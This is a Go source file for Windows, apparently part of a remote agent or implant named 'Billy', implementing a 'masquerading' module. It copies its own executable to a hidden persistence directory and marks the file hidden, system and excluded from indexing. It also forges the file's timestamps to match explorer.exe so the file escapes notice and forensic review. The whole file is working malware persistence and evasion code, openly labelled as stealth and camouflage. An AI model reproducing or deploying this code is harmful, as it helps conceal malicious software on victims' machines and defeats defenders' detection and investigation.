//go:build windows

package masquerading

import (
	"Billy/agent/internal/pathutil"
	"Billy/domain/constants"
	"fmt"
	"os"
	"path/filepath"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
)

type windowsMasquerading struct{}

func newMasquerading() Masquerading {
	return &windowsMasquerading{}
}

var (
	kernel32               = windows.NewLazyDLL("kernel32.dll")
	procSetFileAttributesW = kernel32.NewProc("SetFileAttributesW")
)

const (
	fileAttributeHidden            = 0x2
	fileAttributeSystem            = 0x4
	fileAttributeNotContentIndexed = 0x2000
)

func (m *windowsMasquerading) Relocate() (string, error) {
	if err := os.MkdirAll(constants.PersistenceDir_Windows, 0700); err != nil {
		return "", fmt.Errorf("cannot create persistence dir: %w", err)
	}

	selfPath, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("cannot resolve self path: %w", err)
	}

	if pathutil.SamePath(selfPath, constants.HiddenPath_Windows) {
		return constants.HiddenPath_Windows, nil
	}

	selfData, err := os.ReadFile(selfPath)
	if err != nil {
		return "", fmt.Errorf("cannot read self: %w", err)
	}

	finalPath := constants.HiddenPath_Windows
	tmpPath := finalPath + ".tmp"
	if err := os.WriteFile(tmpPath, selfData, 0755); err != nil {
		return "", fmt.Errorf("cannot write staging copy: %w", err)
	}

	if _, err := os.Stat(finalPath); err == nil {
		stalePath := finalPath + ".old"
		_ = os.Remove(stalePath)
		if err := os.Rename(finalPath, stalePath); err != nil {
			_ = os.Remove(tmpPath)
			return "", fmt.Errorf("cannot rotate existing binary: %w", err)
		}
	}

	if err := os.Rename(tmpPath, finalPath); err != nil {
		_ = os.Remove(tmpPath)
		return "", fmt.Errorf("cannot place final copy: %w", err)
	}

	if err := os.Remove(finalPath + ".old"); err != nil {
		_ = Camouflage(finalPath + ".old")
	}

	info, err := os.Stat(finalPath)
	if err != nil {
		return "", fmt.Errorf("final file missing: %w", err)
	}
	if info.Size() == 0 {
		return "", fmt.Errorf("final file is empty")
	}

	return finalPath, nil
}

func Camouflage(path string) error {
	if err := setStealthAttributes(path); err != nil {
		return err
	}
	return matchFileTimes(path)
}

func (m *windowsMasquerading) Camouflage(path string) error {
	return Camouflage(path)
}

func setStealthAttributes(path string) error {
	ptr, err := windows.UTF16PtrFromString(path)
	if err != nil {
		return err
	}
	attrs := uintptr(fileAttributeHidden | fileAttributeSystem | fileAttributeNotContentIndexed)
	r1, _, callErr := procSetFileAttributesW.Call(uintptr(unsafe.Pointer(ptr)), attrs)
	if r1 == 0 {
		return callErr
	}
	return nil
}

func matchFileTimes(dst string) error {
	refTime := time.Now().Add(-96 * time.Hour)
	if info, err := os.Stat(filepath.Join(os.Getenv("WINDIR"), "explorer.exe")); err == nil {
		refTime = info.ModTime()
	}
	ft := windows.NsecToFiletime(refTime.UnixNano())

	ptr, err := windows.UTF16PtrFromString(dst)
	if err != nil {
		return err
	}
	handle, err := windows.CreateFile(ptr, windows.GENERIC_WRITE, windows.FILE_SHARE_READ, nil, windows.OPEN_EXISTING, windows.FILE_ATTRIBUTE_NORMAL, 0)
	if err != nil {
		return err
	}
	defer windows.CloseHandle(handle)
	return windows.SetFileTime(handle, &ft, &ft, &ft)
}
